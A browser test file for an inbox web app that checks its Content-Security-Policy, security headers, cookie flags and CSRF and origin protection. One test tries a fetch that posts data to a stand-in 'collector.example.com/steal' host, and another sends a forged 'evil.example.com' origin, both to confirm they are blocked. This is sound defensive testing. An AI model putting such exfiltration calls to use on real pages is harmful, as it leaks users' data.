// The security headers and the strict Content-Security-Policy, seen from the browser. (The fixture also fails any
// other test that sees a console error or a policy violation, which is how the whole suite checks the CSP.)
import { expect, test } from "../helpers/app";
import { openInbox } from "../helpers/ui";

const directive = (policy: string, name: string) => policy.split(";").map((d) => d.trim()).find((d) => d === name || d.startsWith(`${name} `)) ?? "";

test("the page is served with a strict policy and the other security headers", async ({ request }) => {
  const response = await request.get("/");
  const policy = response.headers()["content-security-policy"] ?? "";
  expect(directive(policy, "default-src")).toBe("default-src 'self'");
  expect(directive(policy, "script-src")).toBe("script-src 'self'"); // no unsafe-inline, no unsafe-eval, no other host
  expect(directive(policy, "object-src")).toBe("object-src 'none'");
  expect(directive(policy, "frame-ancestors")).toBe("frame-ancestors 'none'");
  // Besides the app itself, only the five paths of a model on this computer (features/local-ai).
  const local = ["/api/tags", "/api/show", "/api/chat", "/v1/models", "/v1/chat/completions"].map((path) => `http://127.0.0.1:*${path}`);
  expect(directive(policy, "connect-src")).toBe(["connect-src 'self'", ...local].join(" "));
  expect(directive(policy, "base-uri")).toBe("base-uri 'none'");
  expect(policy).not.toContain("unsafe-eval");
  expect(policy).not.toMatch(/script-src[^;]*unsafe-inline/);
  const headers = response.headers();
  expect(headers["x-content-type-options"]).toBe("nosniff");
  expect(headers["referrer-policy"]).toBe("same-origin");
  expect(headers["x-frame-options"]).toBe("DENY");
  expect(headers["strict-transport-security"]).toContain("max-age=");
});

test("API answers carry the same headers, and errors have a code and a short message, no stack trace", async ({ request }) => {
  const missing = await request.get("/api/nothing-here");
  expect(missing.status()).toBe(404);
  expect(missing.headers()["content-security-policy"]).toContain("default-src 'self'");
  const body = await missing.json();
  expect(Object.keys(body)).toEqual(["error"]);
  expect(Object.keys(body.error).sort()).toEqual(["code", "message"]);
  const denied = await request.get("/api/inbox");
  expect(denied.status()).toBe(401);
  expect(JSON.stringify(await denied.json())).not.toMatch(/Traceback|File "|\.py/);
});

test("the built page has no inline script and no inline event handler", async ({ request }) => {
  const html = await (await request.get("/")).text();
  expect(html).not.toMatch(/<script(?![^>]*\bsrc=)[^>]*>/i);
  expect(html).not.toMatch(/\son[a-z]+\s*=/i);
  expect(html).not.toMatch(/javascript:/i);
});

test("robots.txt keeps every crawler out", async ({ request }) => {
  const text = await (await request.get("/robots.txt")).text();
  expect(text).toContain("Disallow: /");
});

test("the browser really refuses an inline script, which proves the policy is in force", async ({ page, allowConsole }) => {
  allowConsole(/violates the following Content Security Policy directive/);
  await openInbox(page);
  const ran = await page.evaluate(() => {
    const script = document.createElement("script");
    script.textContent = "window.__inlineRan = true";
    document.head.append(script);
    return (window as unknown as { __inlineRan?: boolean }).__inlineRan === true;
  });
  expect(ran).toBe(false);
  await expect.poll(() => page.evaluate(() => (window as unknown as { __csp: string[] }).__csp.length)).toBeGreaterThan(0);
  expect(await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp[0])).toContain("script-src");
  await page.evaluate(() => ((window as unknown as { __csp: string[] }).__csp = [])); // expected: do not fail the test for it
});

test("the page cannot send anything to another host", async ({ page, allowConsole }) => {
  allowConsole(/Refused to connect|violates the following Content Security Policy directive/);
  await openInbox(page);
  const outcome = await page.evaluate(async () => {
    try {
      await fetch("https://collector.example.com/steal", { method: "POST", body: "x" });
      return "sent";
    } catch {
      return "blocked";
    }
  });
  expect(outcome).toBe("blocked");
  await page.evaluate(() => ((window as unknown as { __csp: string[] }).__csp = []));
});

test("the session cookie cannot be read by scripts and is only sent for the app's own site", async ({ page, context }) => {
  await openInbox(page);
  const cookies = await context.cookies();
  const session = cookies.find((c) => /session/.test(c.name));
  expect(session, "a session cookie").toBeTruthy();
  expect(session!.httpOnly).toBe(true);
  expect(session!.sameSite).toBe("Strict");
  expect(await page.evaluate(() => document.cookie)).toBe("");
});

test("a change without the page's own token, or from another origin, is refused", async ({ page }) => {
  await openInbox(page);
  const noToken = await page.request.post("/api/threads/archive", { data: { thread_ids: ["t08"] }, headers: { "Idempotency-Key": "7b0e2b1c-5a3d-4e0f-9a55-0c7f5a1d3e11" } });
  expect(noToken.status()).toBe(403);
  const { csrf_token } = (await (await page.request.get("/api/session")).json()) as { csrf_token: string };
  const wrongOrigin = await page.request.post("/api/threads/archive", {
    data: { thread_ids: ["t08"] },
    headers: { "X-CSRF-Token": csrf_token, "Idempotency-Key": "7b0e2b1c-5a3d-4e0f-9a55-0c7f5a1d3e12", Origin: "https://evil.example.com" },
  });
  expect(wrongOrigin.status()).toBe(403);
  const noKey = await page.request.post("/api/threads/archive", {
    data: { thread_ids: ["t08"] },
    headers: { "X-CSRF-Token": csrf_token, Origin: new URL(page.url()).origin },
  });
  expect(noKey.status()).toBe(422);
  // nothing was archived by any of them
  const inbox = await (await page.request.get("/api/inbox")).json();
  expect(inbox.threads.t08).toBeTruthy();
});
